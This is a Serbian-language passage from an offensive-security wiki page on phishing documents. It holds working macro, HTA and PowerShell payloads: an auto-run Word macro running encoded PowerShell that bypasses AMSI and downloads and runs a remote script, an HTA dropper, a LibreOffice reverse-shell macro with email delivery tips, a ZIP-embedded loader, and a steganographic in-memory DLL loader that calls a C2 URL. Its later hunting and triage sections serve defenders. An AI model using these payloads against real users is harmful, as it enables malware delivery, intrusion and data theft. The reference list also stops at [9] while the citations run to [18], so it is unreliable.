# <span class="translation-source-anchor" id="phishing-files--documents"></span>Фишинг датотеке и документи

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Office документи

Microsoft Word проверава податке у датотеци пре него што је отвори. Провера података се обавља идентификовањем структуре података у складу са стандардом OfficeOpenXML. Ако дође до грешке при идентификацији структуре података, анализирана датотека неће бити отворена.

Обично Word датотеке које садрже макрое користе екстензију `.docm`. Међутим, могуће је преименовати датотеку променом екстензије, а ипак задржати могућност покретања макроа.\
На пример, RTF датотека по дизајну не подржава макрое, али DOCM датотека преименована у RTF биће обрађена у програму Microsoft Word и моћи ће да покреће макрое.\
Исти унутрашњи механизми важе за све програме пакета Microsoft Office (Excel, PowerPoint итд.).

Следећом командом можете да проверите које ће екстензије покретати неки Office програми:

```bash
assoc | findstr /i "word excel powerp"
```

DOCX датотеке које упућују на удаљени шаблон (File –Options –Add-ins –Manage: Templates –Go) који садржи макрое такође могу да „покрећу“ макрое.

### <span class="translation-source-anchor" id="external-image-load"></span>Учитавање спољне слике

Идите на: _Insert --> Quick Parts --> Field_\
_**Categories**: Links and References, **Filed names**: includePicture, и **Filename or URL**:_ http://<ip>/whatever

![Office документи - учитавање спољне слике: Идите на: Insert -- Quick Parts -- Field](<../../images/image (155).png>)

Ако анализирате примљени документ, а не правите нови, погледајте [Анализа VBA макроа: бескорисни код и UserForms](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms).

### <span class="translation-source-anchor" id="macros-backdoor"></span>Макро задња врата

Макрои се могу користити за покретање произвољног кода из документа.

#### <span class="translation-source-anchor" id="autoload-functions"></span>Функције аутоматског учитавања

Што су чешће, већа је вероватноћа да ће их AV открити.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>Примери кода за макрое

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>Excel `Workbook_Open` са фрагментима payload-а у ћелијама

Макро у `.xlsm` датотеци може да чува кодирани извршни фајл у ћелијама радног листа, уместо у VBA изворном коду. У описаном примеру, `Workbook_Open` позива рутину која спаја Base64 податке из `Sheets("Sheet 1").Range("D11")` и наредних ћелија све до празне, декодира их, уписује у `%ProgramData%` и покреће. Макро мора бити омогућен или му мора бити дозвољено аутоматско покретање; одломак приказује само реконструкцију из ћелија, а не помоћне функције за декодирање и уписивање датотеке.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

Пријављена рутина уписује датотеку и покреће је само када је `Dir(payload) = ""`. Ако та путања већ постоји, при наредним отварањима прескаче обе радње.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>Ручно уклањање метаподатака

Идите на **Датотека > Информације > Провери документ > Провери документ**, чиме ће се отворити Провера документa. Кликните на **Провери** , а затим на **Уклони све** поред ставке **Својства документа и лични подаци**.

#### <span class="translation-source-anchor" id="doc-extension"></span>Екстензија DOC

Када завршите, изаберите падајући мени **Save as type** , па промените формат из **`.docx`** у **Word 97-2003 `.doc`**.\
Урадите ово зато што **не можете да сачувате макрое унутар `.docx`** и зато што постоји **стигма** **око** екстензије за документе са омогућеним макроима **`.docm`** (нпр. икона сличице има огроман `!`, а неки веб/мејл гејтвеји их у потпуности блокирају). Зато је ова **застарела екстензија `.doc` најбољи компромис**.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>Генератори злонамерних макроа

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Митски генератор макроа**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>LibreOffice ODT макрои који се аутоматски покрећу (Basic)

LibreOffice Writer документи могу да садрже Basic макрое и да их аутоматски изврше када се датотека отвори, повезивањем макроа са догађајем **Отвори документ** (Алатке → Прилагоди → Догађаји → Отвори документ → Макро…).<sup>[[1]](#references)</sup> Једноставан макро за обрнуту љуску изгледа овако:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

Обратите пажњу на удвојене наводнике (`""`) унутар ниске – LibreOffice Basic их користи за екранирање дословних наводника, тако да корисни терети који се завршавају са `...==""")` одржавају уравнотеженим и унутрашњу команду и аргумент за Shell.

Савети за испоруку:

- Сачувајте као `.odt` и повежите макро са догађајем документа како би се одмах покренуо при отварању.
- Када шаљете е-пошту помоћу `swaks`, користите `--attach @resume.odt` (знак `@` је неопходан да би се послали бајтови датотеке, а не ниска са називом датотеке, као прилог). Ово је кључно када се злоупотребљавају SMTP сервери који прихватају произвољне примаоце `RCPT TO` без провере.

## <span class="translation-source-anchor" id="hta-files"></span>HTA датотеке

HTA је Windows програм који **обједињује HTML и скриптне језике (као што су VBScript и JScript)**. Он генерише кориснички интерфејс и извршава се као апликација са „потпуним поверењем“, без ограничења безбедносног модела прегледача.

HTA се извршава помоћу **`mshta.exe`**, који се обично **инсталира** заједно са **Internet Explorer-ом**, што значи да **`mshta` зависи од IE-а**. Стога, ако је деинсталиран, HTA датотеке неће моћи да се изврше.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>Лажне картице прилога у HTML е-пошти

HTML е-пошта може да опонаша изворну картицу за преглед прилога неког провајдера, уместо да садржи прави прилог. Talos је уочио Gmail картицу поново састављену од четири уметнута PNG MIME дела кодирана у Base64. Цела визуелна контролна област била је обухваћена једним сидром, а вредност примаоца у `?m=<target-id>` омогућавала је праћење по примаоцу. Веза је почињала са `//`, а не са `http://` или `https://`; прегледачи разрешавају тај облик релативан у односу на протокол, али алати за издвајање URL-ова који препознају само потпуно квалификоване URL-ове могу да га пропусте.<sup>[[11]](#references)</sup>

Током анализе прегледајте сирови MIME уместо да верујете приказаној листи прилога. Реконструишите како уметнути делови слике образују визуелну картицу, идентификујте сидро које је обухвата и нормализујте вредности `href` релативне у односу на протокол пре издвајања URL-ова.<sup>[[11]](#references)</sup>

За тестирање лажирања пошиљаоца у коверти/заглављу и усклађености DMARC-а погледајте [Мере против лажирања SMTP поште](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender).

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>Принудна NTLM аутентификација

Постоји неколико начина да се **„на даљину“ принуди NTLM аутентификација**; на пример, можете да додате **невидљиве слике** у имејлове или HTML садржај коме ће корисник приступити (чак и HTTP MitM?). Или пошаљите жртви **путању до датотека** које ће **покренути** **аутентификацију** већ самим **отварањем фасцикле.**

**Проверите ове идеје и још много тога на следећим страницама:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLM релеј

Не заборавите да не можете само да украдете хеш или податке за аутентификацију, већ и да **изведете NTLM релеј нападе**:

- [**NTLM релеј напади**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (NTLM релеј до сертификата)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>LNK до `ftp.exe` за припрему локалних команди

Пречица може да покрене `ftp.exe -s:icon.ico` са текстуалном датотеком команди прерушеном у слику.<sup>[[12]](#references)</sup> Опција `-s:` чита локалне FTP команде; у оперативном систему Windows 8 и новијим верзијама, та датотека мора бити кодирана у UTF-8 формату.<sup>[[13]](#references)</sup> Ред који почиње знаком `!` покреће локалну команду преко `cmd /c`, без слања те команде FTP серверу. За овај начин локалног извршавања није потребна FTP веза.<sup>[[14]](#references)</sup> У описаном ланцу, FTP скрипта је дошла до друге датотеке команди. Важан је цео ред са знаком `!`: само `!more res.ico` приказује датотеку, док цевовод ка `cmd` извршава њен садржај.<sup>[[12]](#references)[[14]](#references)</sup>

У истом ланцу је коришћен периодични задатак који је поново читао уписиву датотеку команди, уместо да се за свако ажурирање инсталира нова извршна датотека. Радња задатка била је `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd`; датотека је садржала команду која је при покретању преузимала упутства. Сродна варијанта је пре заказаног покретања преузимала заменску датотеку команди. Датотека мора да постоји и да буде читљива када се задатак покрене; `conhost` не подиже ниво привилегија задатка изнад подешеног корисничког токена.<sup>[[12]](#references)</sup> Погледајте [извршавање заказаних задатака](../../windows-hardening/lateral-movement/atexec.md) за детаље о функционисању задатака.

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>Пречица у VHDX-у са скривеним MSI-јем и документом-мамцем

Монтирани VHDX може да прикаже видљиву LNK пречицу, а да MSI и табела-мамац остану скривени у истом волумену. У описаном ланцу, LNK је користио `cmd.exe /c Visa_Details.msi & Attachment-2.xls`. Раздвајач `&` отвара документ-мамац чак и ако команда за инсталацију не успе; отварање документа није доказ да је инсталација успела. Ово је варијанта испоруке за [извршавање прилагођених радњи MSI-ја](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md), а не ескалација привилегија посредством MSI-ја сама по себи.<sup>[[12]](#references)</sup>

За овај MSI, `CustomAction.Type` **194** комбинује EXE смештен у табели `Binary` (**2**) са заставицама за игнорисање повратног кода (**64**) и асинхроно извршавање (**128**). Комбинација **64 + 128** значи да Windows Installer не чека да се EXE заврши; сама заставица 128 би чекала крај секвенце.<sup>[[15]](#references)[[16]](#references)</sup> Проверите `Source` радње у односу на табелу `Binary` и њен положај у `InstallExecuteSequence` пре него што извршавање припишете том уграђеном EXE-у.<sup>[[12]](#references)[[15]](#references)</sup> [UNC путања WebDAV-а може да испоручи удаљени MSI](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), али то је другачија почетна тачка.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>LNK učitavači + ZIP-ugrađeni payload-i (fileless lanac)

Veoma efikasne kampanje isporučuju ZIP koji sadrži dva legitimna dokumenta-mamca (PDF/DOCX) i zlonamerni .lnk. Trik je u tome što je stvarni PowerShell učitavač smešten unutar sirovih bajtova ZIP-a, iza jedinstvenog markera, a .lnk ga izdvaja i pokreće u potpunosti u memoriji.<sup>[[2]](#references)</sup>

Tipičan tok koji implementira .lnk PowerShell jednolinijska komanda:

1) Pronalazi originalni ZIP na uobičajenim putanjama: Desktop, Downloads, Documents, %TEMP%, %ProgramData% i u nadređenoj fascikli trenutnog radnog direktorijuma.
2) Čita bajtove ZIP-a i pronalazi hardkodirani marker (npr. xFIQCV). Sve nakon markera predstavlja ugrađeni PowerShell payload.
3) Kopira ZIP u %ProgramData%, raspakuje ga tamo i otvara dokument-mamac .docx kako bi delovao legitimno.
4) Zaobiđi AMSI za trenutni proces: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) Dekodira sledeću fazu (npr. uklanja sve znakove #) i izvršava je u memoriji.

Primer PowerShell osnove za izdvajanje i pokretanje ugrađene faze:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

Napomene
- Isporuka često zloupotrebljava poddomene renomiranih PaaS platformi (npr. *.herokuapp.com) i može da ograniči pristup payload-ima (isporučujući bezopasne ZIP-ove na osnovu IP adrese/UA).
- Sledeća faza često dešifruje shellcode kodiran u base64/XOR obliku i izvršava ga pomoću Reflection.Emit + VirtualAlloc kako bi se smanjili tragovi na disku.

Postojanost korišćena u istom lancu
- Otmica COM TypeLib-a za Microsoft Web Browser kontrolu, zbog čega IE/Explorer ili bilo koja aplikacija koja je ugrađuje automatski ponovo pokreće payload.<sup>[[2]](#references)[[4]](#references)</sup> Detalje i komande spremne za upotrebu pogledajte ovde:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- ZIP datoteke koje sadrže ASCII marker (npr. xFIQCV) dodat na podatke arhive.
- .lnk koji pretražuje nadređene fascikle i korisničke fascikle kako bi pronašao ZIP i otvorio dokument-mamac.
- Onemogućavanje AMSI-ja pomoću `[System.Management.Automation.AmsiUtils]::amsiInitFailed`.
- Duge poslovne prepiske koje se završavaju linkovima na pouzdanim PaaS domenima.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>Prvo prikazivanje LNK mamca → postojanost putem zakazanog zadatka → učitavanje CPL-a sa pouzdane lokacije

Još jedan obrazac koji se ponavlja jeste **`.lnk` koji se predstavlja kao dokument** , a koji odmah otvara bezopasni mamac, dok u pozadini priprema stvarni lanac.<sup>[[3]](#references)</sup>

Uočeni tok:
1. Prečica se **predstavlja kao PDF** i koristi `conhost.exe` ili sličan posrednički proces da pokrene zamaskirani PowerShell program za preuzimanje.
2. PowerShell deli očigledne tokene (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`) kako bi naivna otkrivanja koja traže `iwr`, `gci`, `ren`, `cpi` ili `schtasks` propustila komandu.
3. Program za pripremu prvo preuzima **dokument-mamac**, otvara ga za žrtvu, a zatim u pozadini ponovo sastavlja zlonamerne datoteke.
4. Payloadi mogu biti zapisani sa **obmanjujućim ekstenzijama** , a zatim preimenovani uklanjanjem suvišnih znakova, čime se odlaže pojava očiglednih artefakata `.exe` / `.cpl`.
5. Postojanost se obezbeđuje pomoću **zakazanog zadatka koji se pokreće svakog minuta** i pokreće pouzdanu host binarnu datoteku sa putanje u koju korisnik može da upisuje.

Minimalni tragovi za lov na pretnje na osnovu ovog obrasca:

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

Prepoznatljiv koristan raspored za pripremu je:
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` ili `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>Zašto je druga faza prikrivena

U studiji slučaja kompanije Rapid7, zakazani zadatak je više puta pokretao **`Fondue.exe`** iz direktorijuma `C:\Users\Public\`. Pošto je **`APPWIZ.cpl`** bio smešten pored njega i izvozio **`RunFODW`**, pouzdana Microsoftova binarna datoteka učitavala je CPL napadača umesto legitimne sistemske kopije.

CPL zatim:
- Čita blob **AES-256-CBC** iz putanje `C:\Windows\Tasks\editor.dat`
- Dešifruje ga pomoću **Windows CNG / `bcrypt.dll`**
- Dodeljuje izvršivu memoriju i kopira dešifrovani šel-kod
- Indirektno ga izvršava tako što prosleđuje pokazivač na šel-kod kao povratni poziv za **`EnumUILanguagesW`**

Taj poslednji korak vredi posebno istražiti: malver često izbegava direktan skok `((void(*)())buf)()` i umesto toga zloupotrebljava **legitimni WinAPI koji prima funkciju povratnog poziva** za prenos izvršavanja.

Dešifrovani payload u ovoj kampanji bio je šel-kod **Donut** , koji je zatim u potpunosti mapirao završni PE u memoriju i zakrpio **AMSI/WLDP/ETW** u aktuelnom procesu pre nego što je predao izvršavanje. Detaljnije napomene o bočnom učitavanju i naknadnoj obradi u memoriji potražite u:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

Praktične polazne tačke za lov na pretnje:
- `.lnk` pokreće `powershell.exe` ili `conhost.exe`, nakon čega se prikazuje vidljiv dokument-mamac.
- Kratkotrajna preuzimanja u **`C:\Users\Public\`** , nakon kojih odmah slede preimenovanja sa besmislenih ekstenzija.
- Zakazani zadaci sa bezazlenim imenima, kao što je `GoogleErrorReport`, koji se izvršavaju iz **direktorijuma u koje korisnik može da upisuje**.
- Pouzdane binarne datoteke učitavaju datoteke **`.cpl` / `.dll`** iz istog direktorijuma koji nije sistemski.
- Tekstualni blobovi u Base64 formatu zapisani u direktorijum **`C:\Windows\Tasks\`** , koje zatim čita modul učitan bočnim putem.

Za direktno udaljeno učitavanje apleta umesto bočnog učitavanja lokalnog CPL-a, pogledajte [aplete kontrolne table preko WebDAV-a](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav).

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>Payloadi omeđeni steganografskim oznakama u slikama (PowerShell pokretač)

Nedavni lanci učitavanja isporučuju zamaskirani JavaScript/VBS koji dekodira i pokreće PowerShell pokretač u Base64 formatu. Taj pokretač preuzima sliku (često GIF) koja sadrži .NET DLL kodiran u Base64 formatu i skriven kao običan tekst između jedinstvenih početnih i završnih oznaka. Skripta traži ove razdelnike (primeri zabeleženi u praksi: «<<sudo_png>> … <<sudo_odt>>>»), izdvaja tekst između njih, dekodira ga iz Base64 u bajtove, učitava sklop u memoriju i poziva poznatu ulaznu metodu sa C2 URL-om.<sup>[[5]](#references)</sup>

Tok rada
- Faza 1: Arhivirani JS/VBS dropper → dekodira ugrađeni Base64 → pokreće PowerShell pripremnu fazu sa -nop -w hidden -ep bypass.
- Faza 2: PowerShell pripremna faza → preuzima sliku, izdvaja Base64 omeđen markerima, učitava .NET DLL u memoriju i poziva njegovu metodu (npr. VAI), prosleđujući C2 URL i opcije.
- Faza 3: Učitavač preuzima završni sadržaj i obično ga ubacuje tehnikom procesnog izdubljivanja u pouzdani binarni fajl (najčešće MSBuild.exe).<sup>[[7]](#references)[[8]](#references)</sup> Više o procesnom izdubljivanju i izvršavanju preko pouzdanih pomoćnih programa pročitajte ovde:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

Primer PowerShell komande za izdvajanje DLL-a iz slike i pozivanje .NET metode u memoriji:

<details>
<summary>PowerShell alat za izdvajanje steganografskog sadržaja i učitavanje</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

Napomene
- Ovo je ATT&CK T1027.003 (steganografija/sakrivanje markera).<sup>[[6]](#references)</sup> Markeri se razlikuju među kampanjama.
- Zaobilaženje AMSI/ETW-a i deobfuskacija nizova često se primenjuju pre učitavanja sklopa.
- Potraga: skenirajte preuzete slike u potrazi za poznatim razdelnicima; identifikujte PowerShell procese koji pristupaju slikama i odmah dekodiraju Base64 blokove.

Pogledajte i alate za steganografiju i tehnike izdvajanja:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>JS/VBS dropperi → PowerShell priprema putem Base64 kodiranja

Česta početna faza je mala, snažno zamaskirana datoteka `.js` ili `.vbs` isporučena unutar arhive. Njena jedina svrha je da dekodira ugrađeni Base64 niz i pokrene PowerShell sa `-nop -w hidden -ep bypass` radi pokretanja sledeće faze preko HTTPS-a.<sup>[[5]](#references)</sup>

Osnovna logika (apstraktno):
- Pročitaj sadržaj sopstvene datoteke
- Pronađi Base64 blok između nasumičnih nizova
- Dekodiraj u ASCII PowerShell
- Pokreni pomoću `wscript.exe`/`cscript.exe`, uz pozivanje `powershell.exe`

Indikatori za potragu
- Arhivirani JS/VBS prilozi koji pokreću `powershell.exe`, uz `-enc`/`FromBase64String` u komandnoj liniji.
- `wscript.exe` pokreće `powershell.exe -nop -w hidden` iz privremenih putanja korisnika.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>MSC dokumenti kao izvršni kontejneri (GrimResource)

Datoteke Microsoft Management Console-a (`.msc`) su XML definicije konzole koje se obično otvaraju pomoću `mmc.exe`. **GrimResource** zloupotrebljava referencu `StringTable` na resurs `apds.dll` koji sadrži stari XSS propust, pa otvaranje tako pripremljene konzole pokreće JavaScript unutar `mmc.exe`. Uočeni uzorci kombinovali su obfuskaciju zasnovanu na `transformNode` sa alatom **DotNetToJScript** da bi pokrenuli .NET sadržaj bez uobičajenog puta preko Office makroa.<sup>[[9]](#references)</sup>

Za statičku trijažu, tretirajte nepouzdani MSC kao tekst i **nemojte** ga otvarati dvostrukim klikom:<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

Ključni pokazatelji tokom izvršavanja su da `mmc.exe` učitava CLR ili skriptne komponente, uspostavlja mrežne veze ili pokreće `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` ili neočekivanu izvršnu datoteku. Format je legitiman, pa bi detekcije trebalo da povezuju **izvor + sumnjiv XML/skriptni sadržaj + ponašanje procesa `mmc.exe`** , umesto da blokiraju sve MSC datoteke.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>PDF/QR preusmerivači i uslovno isporučivanje sadržaja

PDF-u nije potreban eksploit da bi bio koristan. U novijim kampanjama, u dokumentu bezazlenog izgleda nalazi se **QR kod ili obična veza** , sesija pregledača se izmešta izvan kontrola e-pošte, a odredište se personalizuje adresom primaoca. Microsoft je dokumentovao PDF-ove iz 2025. čiji su URL-ovi u QR kodovima bili jedinstveni za svakog primaoca i vodili do infrastrukture za krađu akreditiva RaccoonO365; paralelni lanac koristio je uslovljavanje na osnovu IP adrese/okruženja da bi odabranim posetiocima vratio putanju do JavaScript/MSI datoteke, a skenerima ili nedozvoljenim klijentima bezazleni PDF.<sup>[[10]](#references)</sup>

Proverite i radnje u PDF-u i prikazane QR kodove. QR kod može biti nacrtan kao vektorska grafika, a ne sačuvan kao slika koja se može izdvojiti, zato rasterizujte svaku stranicu i izdvojte ugrađene slike:

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

Proverite dekodirana odredišta i preusmeravanja iz izolovanog sistema za analizu, bez prijavljivanja. Korisni pokazatelji za lov na pretnje uključuju PDF-ove koji sadrže samo QR kod uz gotovo prazno telo poruke, imejl primaoca ugrađen u parametar upita, nekoliko preusmeravanja preko pouzdanih usluga hostinga i različit sadržaj koji se vraća u zavisnosti od IP adrese, geolokacije, kolačića, zaglavlja referera ili korisničkog agenta. Uporedite zahteve pomoću kontrolisanih profila jer jedno preuzimanje u sandbox okruženju može dobiti samo mamac.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>Windows datoteke za krađu NTLM heševa

Pogledajte stranicu o **mestima za krađu NTLM akreditiva**:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [HTB Job – LibreOffice makro → IIS veb-školjka → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – kampanja ZipLine: sofisticirani fišing napad usmeren na kompanije u SAD](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – zlonamerni softver à la Mode: praćenje taktika grupe Dropping Elephant kroz lanac učitavača s temom Kine](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [Otmica TypeLib-a – nova tehnika COM postojanosti (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – učitavač PhantomVAI isporučuje razne programe za krađu informacija](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – steganografija (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – praznjenje procesa (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – posredničko izvršavanje preko pouzdanih razvojnih alata: MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource: Microsoft Management Console za početni pristup i izbegavanje detekcije](https://www.elastic.co/security-labs/threat-command/grimresource)
